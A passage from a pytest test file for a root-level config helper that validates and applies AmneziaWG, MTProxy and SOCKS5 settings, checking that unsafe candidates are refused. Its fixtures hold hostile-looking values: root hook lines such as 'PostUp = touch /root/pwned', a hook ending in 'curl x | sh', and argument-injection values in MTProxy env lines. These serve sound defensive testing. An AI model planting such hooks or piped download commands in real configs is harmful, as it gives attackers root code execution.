    # Act
    with applier.h.apply_lock():
        rc = applier.h.main(applier.argv, stdout=io.StringIO(), stderr=(err := io.StringIO()))

    # Assert
    assert rc == EXIT_COMMAND_FAILED
    assert "still running" in err.getvalue()
    assert {target: target.read_text(encoding="utf-8") for target in applier.targets} == applier.live


# Invariant: every command an apply runs is bounded by a timeout, so a hung
# systemctl/xray/awg can never hold the apply lock forever.
def test_apply_bounds_every_command(applier: SimpleNamespace) -> None:
    # Arrange
    real_run = applier.world.run
    timeouts: list[object] = []

    def run(args: list[str], **kwargs: Any) -> subprocess.CompletedProcess[str]:
        timeouts.append(kwargs.get("timeout"))
        return real_run(args, **kwargs)

    applier.h.subprocess.run = run

    # Act
    rc = applier.h.main(applier.argv, stdout=io.StringIO(), stderr=io.StringIO())

    # Assert
    assert rc == 0 and timeouts
    assert all(isinstance(t, float) and 0 < t <= 60 for t in timeouts)


# Invariant: a command that times out is a command failure (exit 70) with a
# message naming it — never an uncaught TimeoutExpired.
@pytest.mark.parametrize("helper_fixture", ["awg", "xray", "mtp", "socks"])
def test_command_timeout_is_a_helper_error(request: pytest.FixtureRequest, helper_fixture: str) -> None:
    # Arrange
    world = request.getfixturevalue(helper_fixture)
    world.run.on("systemctl", exc=subprocess.TimeoutExpired(["systemctl"], 30))

    # Act
    code, message = _code(world.h, lambda: world.h.run_command(["systemctl", "restart", "x"]))

    # Assert
    assert code == EXIT_COMMAND_FAILED and message == "systemctl timed out after 30s"


# Invariant: awg-quick/wg-quick get the strip input as `<iface>.conf` in a
# private directory (they refuse any other file name), and it is removed after.
@pytest.mark.parametrize("action", ["validate", "apply"])
def test_awg_strip_input_is_named_after_the_interface(awg: SimpleNamespace, action: str) -> None:
    # Arrange — fixture candidate, everything succeeds

    # Act
    rc = awg.h.main([action, str(awg.candidate)], stdout=io.StringIO(), stderr=io.StringIO())

    # Assert
    assert rc == 0
    strip_inputs = [Path(c[2]) for c in awg.run.calls if c[:2] == ["awg-quick", "strip"]]
    assert len(strip_inputs) == 1
    assert re.fullmatch(r"[a-zA-Z0-9_=+.-]{1,15}\.conf", strip_inputs[0].name)
    assert strip_inputs[0].name == "awg0.conf"
    assert strip_inputs[0].parent.parent == awg.h.CANONICAL_CONFIG.parent
    assert not strip_inputs[0].parent.exists()


# Invariant: the SOCKS5 password on stdin is read with a cap; an oversized one is
# refused (exit 64) before chpasswd runs.
def test_socks5_set_password_input_is_capped(socks: SimpleNamespace) -> None:
    # Arrange
    oversized = io.StringIO("p" * (socks.h.MAX_PASSWORD_CHARS + 1) + "\n")

    # Act
    code, message = _code(socks.h, lambda: socks.h.action_set_password(LOGIN, oversized))

    # Assert
    assert (code, message) == (EXIT_VALIDATION, "password input is too long")
    assert socks.run.calls == []


# ── AWG [Interface] hooks are the operator's (audit Z08-001) ─────────────────

LIVE_AWG = (
    "[Interface]\n"
    "PrivateKey = OLD\n"
    "PostUp = sysctl -w net.ipv4.ip_forward=1; iptables -t nat -A POSTROUTING -s 198.51.100.0/24 -j MASQUERADE\n"
    "PostDown = iptables -t nat -D POSTROUTING -s 198.51.100.0/24 -j MASQUERADE\n"
)


def _awg_live(awg: SimpleNamespace, text: str) -> None:
    awg.h.CANONICAL_CONFIG.parent.mkdir(parents=True, exist_ok=True)
    awg.h.CANONICAL_CONFIG.write_text(text, encoding="utf-8")


# Invariant: a candidate that adds a hook awg-quick would run as root is refused
# (exit 64) by apply AND validate, and the live config stays as it was — however
# the hook is spelled, as long as awg-quick would still read it as one.
@pytest.mark.parametrize(
    "hook",
    [
        pytest.param("PostUp = touch /root/pwned\n", id="postup"),
        pytest.param("PreUp=id\n", id="preup-no-spaces"),
        pytest.param("  predown = id\n", id="lowercase-indented"),
        pytest.param("POSTDOWN\t=\tid\r\n", id="uppercase-tab-crlf"),
        pytest.param("Post\x00Up = id\n", id="nul-inside-key"),
        pytest.param("SaveConfig = true\n", id="saveconfig"),
        pytest.param("PostUp = id # with a comment\n", id="trailing-comment"),
    ],
)
@pytest.mark.parametrize("action", ["apply", "validate"])
def test_awg_refuses_a_new_hook(awg: SimpleNamespace, hook: str, action: str) -> None:
    # Arrange
    _awg_live(awg, "[Interface]\nPrivateKey = OLD\n")
    awg.candidate.write_bytes(f"[interface]\nPrivateKey = NEW\n{hook}".encode())
    err = io.StringIO()

    # Act
    rc = awg.h.main([action, str(awg.candidate)], stdout=io.StringIO(), stderr=err)

    # Assert
    assert rc == EXIT_VALIDATION
    assert "PostUp" in err.getvalue() or "NUL" in err.getvalue()
    assert awg.h.CANONICAL_CONFIG.read_text(encoding="utf-8") == "[Interface]\nPrivateKey = OLD\n"
    assert not [c for c in awg.run.calls if c[:2] in (["awg", "syncconf"], ["awg-quick", "strip"])]


# Invariant: the live config's own hooks are carried over (the bot copies
# [Interface] verbatim) and the apply goes through; changing or dropping one is
# refused.
@pytest.mark.parametrize(
    ("candidate", "rc"),
    [
        pytest.param(LIVE_AWG.replace("OLD", "NEW") + "\n[Peer]\nPublicKey = P\nAllowedIPs = 198.51.100.2/32\n", 0,
                     id="same-hooks"),
        pytest.param(LIVE_AWG.replace("PostUp = ", "PostUp   =   ").replace("\n", "\r\n"), 0, id="same-hooks-reformatted"),
        pytest.param(LIVE_AWG.replace("MASQUERADE\nPostDown", "MASQUERADE; curl x | sh\nPostDown"), EXIT_VALIDATION,
                     id="changed-hook"),
        pytest.param("[Interface]\nPrivateKey = NEW\n", EXIT_VALIDATION, id="dropped-hooks"),
    ],
)
def test_awg_hooks_must_match_the_live_config(awg: SimpleNamespace, candidate: str, rc: int) -> None:
    # Arrange
    _awg_live(awg, LIVE_AWG)
    awg.candidate.write_text(candidate, encoding="utf-8", newline="")

    # Act
    got = awg.h.main(["apply", str(awg.candidate)], stdout=io.StringIO(), stderr=io.StringIO())

    # Assert
    assert got == rc
    expected = candidate if rc == 0 else LIVE_AWG
    assert awg.h.CANONICAL_CONFIG.read_bytes() == expected.encode()


# Invariant: only what awg-quick acts on counts — a commented-out hook, or a
# hook-named key outside [Interface], is no hook (awg-quick ignores both).
def test_awg_hook_parser_follows_awg_quick(awg: SimpleNamespace) -> None:
    # Arrange
    text = (
        b"# PostUp = id\n"
        b"[Interface]\nPrivateKey = K # PostUp = id\n"
        b"[Peer]\nPostUp = id\n"
        b"[INTERFACE]\npostup=a=b\n"
        b"[Interface]x\nPreUp = id\n"
    )

    # Act
    hooks = awg.h.interface_hooks(text)

    # Assert
    assert hooks == [(b"postup", b"a=b")]


# Invariant: with no live config at all, no hook is allowed.
def test_awg_no_hook_without_a_live_config(awg: SimpleNamespace) -> None:
    # Arrange
    awg.candidate.write_text("[Interface]\nPrivateKey = NEW\nPostUp = id\n", encoding="utf-8")

    # Act
    code, message = _code(awg.h, lambda: awg.h.action_apply(str(awg.candidate)))

    # Assert
    assert code == EXIT_VALIDATION and "PostUp" in message
    assert not awg.h.CANONICAL_CONFIG.exists()


# ── MTProxy env values the managed wrapper acts on (audit Z08-004) ───────────


# Invariant: the env values the wrapper turns into the proxy's argv are checked
# like the wrapper checks them — and the proxy is never told to stay root.
@pytest.mark.parametrize(
    ("line", "message"),
    [
        pytest.param("MTPROTO_RUN_USER=root", "MTPROTO_RUN_USER must not be root", id="run-user-root"),
        pytest.param("MTPROTO_RUN_USER=toor", "MTPROTO_RUN_USER must not be root", id="run-user-uid-0"),
        pytest.param("MTPROTO_RUN_GROUP=root", "MTPROTO_RUN_GROUP must not be root", id="run-group-root"),
        pytest.param("MTPROTO_RUN_GROUP=wheel0", "MTPROTO_RUN_GROUP must not be root", id="run-group-gid-0"),
        pytest.param("MTPROTO_RUN_USER=-u0", "MTPROTO_RUN_USER is not a valid name", id="run-user-option"),
        pytest.param("MTPROTO_RUN_USER=no body", "MTPROTO_RUN_USER is not a valid name", id="run-user-space"),
        pytest.param("MTPROTO_RUN_USER=nobody\t", "MTProxy env file has invalid value", id="control-char"),
        pytest.param("MTPROTO_PORT=+8443", "MTProxy port is invalid", id="port-plus"),
        pytest.param("MTPROTO_PORT=8_443", "MTProxy port is invalid", id="port-underscore"),
        pytest.param("MTPROTO_PORT=٨٤٤٣", "MTProxy port is invalid", id="port-non-ascii-digits"),
        pytest.param("MTPROTO_INTERNAL_STATS_PORT=0", "MTProxy port is invalid", id="stats-port-zero"),
        pytest.param("MTPROTO_INTERNAL_STATS_PORT=70000", "MTProxy port is invalid", id="stats-port-range"),
        pytest.param("MTPROTO_WORKERS=0", "MTPROTO_WORKERS is invalid", id="workers-zero"),
        pytest.param("MTPROTO_WORKERS=2 -S x", "MTPROTO_WORKERS is invalid", id="workers-extra-args"),
        pytest.param("MTPROTO_WORKERS=1025", "MTPROTO_WORKERS is invalid", id="workers-range"),
    ],
)
def test_mtproxy_env_values_are_checked(mtp: SimpleNamespace, monkeypatch: pytest.MonkeyPatch, line: str,
                                        message: str) -> None:
    # Arrange
    monkeypatch.setattr(pwd, "getpwnam", lambda n: SimpleNamespace(pw_uid=0 if n == "toor" else 65534))
    monkeypatch.setattr(grp, "getgrnam", lambda n: SimpleNamespace(gr_gid=0 if n == "wheel0" else 4242))
    path = mtp.candidate / "mtproxy.env"
    path.write_text(VALID_ENV + line + "\n", encoding="utf-8")

    # Act
    code, got = _code(mtp.h, lambda: mtp.h.parse_env(path))

    # Assert
    assert (code, got) == (EXIT_VALIDATION, message)


# Invariant: the values the bot itself writes (adapters/mtproxy.py _env_content
# with the settings defaults) pass, and a refused env never reaches the live dir.
def test_mtproxy_env_bot_defaults_pass_and_refusal_installs_nothing(mtp: SimpleNamespace) -> None:
    # Arrange
    good = mtp.candidate / "mtproxy.env"
    good.write_text(
        VALID_ENV + "MTPROTO_RUN_USER=mtproxy\nMTPROTO_RUN_GROUP=mtproxy\nMTPROTO_INTERNAL_STATS_PORT=8888\n"
        "MTPROTO_WORKERS=1\n",
        encoding="utf-8",
    )
    values = mtp.h.parse_env(good)
    good.write_text(VALID_ENV + "MTPROTO_RUN_USER=root\n", encoding="utf-8")

    # Act
    rc = mtp.h.main(["apply", str(mtp.candidate)], stdout=io.StringIO(), stderr=io.StringIO())

    # Assert
    assert values["MTPROTO_RUN_USER"] == "mtproxy" and values["MTPROTO_WORKERS"] == "1"
    assert rc == EXIT_VALIDATION
    assert not mtp.h.TARGET_ENV.exists()
    assert not [c for c in mtp.run.calls if c[:2] == ["systemctl", "restart"]]


# ── AWG candidate key allowlist (cross-zone follow-up to Z08-001) ────────────


EXAMPLE_AWG = Path(__file__).resolve().parents[1] / "deploy" / "awg" / "awg0.conf.example"


# Invariant: a candidate line outside the per-section allowlist is refused (exit
# 64) by apply AND validate, before anything is run or installed — whatever the
# key's case and spacing, wherever the junk sits (before the first section, in a
# second [Interface], under a header awg-quick does not know).
@pytest.mark.parametrize("action", ["apply", "validate"])
@pytest.mark.parametrize(
    ("candidate", "message"),
    [
        pytest.param("[Interface]\nPrivateKey = NEW\nSaveConfig = true\n", "PostUp", id="saveconfig"),
        pytest.param("[Interface]\nPrivateKey = NEW\nsAvEcOnFiG=true\n", "PostUp", id="saveconfig-mixed-case"),
        pytest.param("[Interface]\nPrivateKey = NEW\n\tPreDown\t=\tid\n", "PostUp", id="predown-tabs"),
        pytest.param("[Interface]\nPrivateKey = NEW\nPOSTDOWN = id\n", "PostUp", id="postdown-upper"),
        pytest.param("[Interface]\nPrivateKey = NEW\nFwMark = 0x1\n", "'fwmark' is not allowed", id="fwmark"),
        pytest.param("[Interface]\nPrivateKey = NEW\nTable = off\n", "'table' is not allowed", id="table"),
        pytest.param("[Interface]\nPrivateKey = NEW\nPost Up = id\n", "'post up' is not allowed", id="split-key"),
        pytest.param("[Interface]\nPrivateKey = NEW\n[Peer]\nPublicKey = P\nPostUp = id\n", "'postup' is not allowed",
                     id="hook-in-peer"),
        pytest.param("[Interface]\nPrivateKey = NEW\n[Peer]\nPublicKey = P\nEndpoint = 192.0.2.1:1\n",
                     "'endpoint' is not allowed", id="peer-endpoint"),
        pytest.param("[Interface]\nPrivateKey = NEW\n[Peer]\nPublicKey = P\nPersistentKeepalive = 25\n",
                     "'persistentkeepalive' is not allowed", id="peer-keepalive"),
        pytest.param("PostUp = id\n[Interface]\nPrivateKey = NEW\n", "before the first section", id="junk-before-section"),
        pytest.param("garbage\n[Interface]\nPrivateKey = NEW\n", "before the first section", id="text-before-section"),
        pytest.param("[Interface]\nPrivateKey = NEW\n[Interface]\nListenPort = 1\n", "a second [Interface]",
                     id="duplicate-interface"),
        pytest.param("[Interface]\nPrivateKey = NEW\n[ Interface ]\nListenPort = 1\n", "unknown section header",
                     id="spaced-header"),
        pytest.param("[Interface]\nPrivateKey = NEW\n[Peers]\nPublicKey = P\n", "unknown section header",
                     id="unknown-header"),
        pytest.param("[Interface] = x\nPrivateKey = NEW\n", "unknown section header", id="header-with-value"),
        pytest.param("[Interface]\nPrivateKey = NEW\nPostUp\n", "not a key = value line", id="bare-key"),
        pytest.param("[Peer]\nPublicKey = P\n", "no [Interface] section", id="no-interface"),
    ],
)
def test_awg_refuses_a_key_outside_the_allowlist(awg: SimpleNamespace, candidate: str, message: str,
                                                  action: str) -> None:
    # Arrange
    _awg_live(awg, "[Interface]\nPrivateKey = OLD\n")
    awg.candidate.write_text(candidate, encoding="utf-8")
    err = io.StringIO()

    # Act
    rc = awg.h.main([action, str(awg.candidate)], stdout=io.StringIO(), stderr=err)

    # Assert
    assert rc == EXIT_VALIDATION
    assert message in err.getvalue()
    assert awg.h.CANONICAL_CONFIG.read_text(encoding="utf-8") == "[Interface]\nPrivateKey = OLD\n"
    assert not awg.run.calls


def _example_interface() -> str:
    """The example's [Interface], placeholders filled in: what an operator's live config holds."""
    text = EXAMPLE_AWG.read_text(encoding="utf-8")
    body = text[text.index("\n[Interface]\n") + 1:]
    return re.sub(r"<[A-Z0-9_]+>", "1", body)


# Invariant: what the bot really writes passes — the operator's example
# [Interface] carried verbatim plus peer blocks from AwgConfigAdapter._peer_block,
# with and without a preshared key — and is installed.
def test_awg_allowlist_passes_what_the_generator_writes(awg: SimpleNamespace, tmp_path: Path) -> None:
    # Arrange
    from adapters.awg_config import AwgConfigAdapter
    from adapters.backup import BackupAdapter
    from adapters.shell_runner import ShellRunner

    adapter = AwgConfigAdapter(config_path=tmp_path / "awg0.conf", interface="awg0",
                               backup=BackupAdapter.__new__(BackupAdapter), shell=ShellRunner(),
                               persistent_keepalive=25)
    interface = _example_interface()
    _awg_live(awg, interface)
    peers = adapter._peer_block(7, 42, "P" * 43 + "=", "S" * 43 + "=", "10.8.0.2", label="phone")
    peers += adapter._peer_block(8, 42, "Q" * 43 + "=", None, "10.8.0.3")
    candidate = interface.rstrip("\n") + "\n\n" + peers
    awg.candidate.write_text(candidate, encoding="utf-8")

    # Act
    rc = awg.h.main(["apply", str(awg.candidate)], stdout=io.StringIO(), stderr=io.StringIO())

    # Assert
    assert rc == 0
    assert awg.h.CANONICAL_CONFIG.read_text(encoding="utf-8") == candidate


# Invariant: the allowlist covers every key the example and the adapter put in
# [Interface] and in [Peer] — a key the bot starts writing is added here first.
def test_awg_allowlist_covers_the_example_and_the_adapter(awg: SimpleNamespace) -> None:
    # Arrange
    from adapters.awg_config import AwgConfigAdapter

    example_keys = {
        line.split("=", 1)[0].strip().lower().encode()
        for line in _example_interface().splitlines()
        if "=" in line.split("#", 1)[0]
    }
    adapter_keys = {
        key.lower().encode()
        for key in AwgConfigAdapter._CRITICAL_INTERFACE_KEYS | AwgConfigAdapter._CLIENT_INTERFACE_KEYS
    }

    # Act
    missing = (example_keys | adapter_keys) - awg.h.INTERFACE_KEYS

    # Assert
    assert not missing
    assert awg.h.PEER_KEYS == {key.lower().encode() for key in AwgConfigAdapter._CRITICAL_PEER_KEYS}


# Invariant: check-live (deploy Phase 1) passes a live config the bot can keep
# applying, passes a host with no live config, and refuses one carrying a key the
# bot's candidates would then be refused for.
@pytest.mark.parametrize(
    ("live", "rc", "out"),
    [
        pytest.param(None, 0, "no live config", id="absent"),
        pytest.param(LIVE_AWG + "\n[Peer]\nPublicKey = P\nAllowedIPs = 198.51.100.2/32\n", 0, "ok", id="ok"),
        pytest.param("[Interface]\nPrivateKey = OLD\nTable = off\n", EXIT_VALIDATION, "'table' is not allowed",
                     id="refused"),
    ],
)
def test_awg_check_live(awg: SimpleNamespace, live: str | None, rc: int, out: str) -> None:
    # Arrange
    if live is not None:
        _awg_live(awg, live)
    stdout, stderr = io.StringIO(), io.StringIO()

    # Act
    got = awg.h.main(["check-live"], stdout=stdout, stderr=stderr)

    # Assert
    assert got == rc
    assert out in stdout.getvalue() + stderr.getvalue()
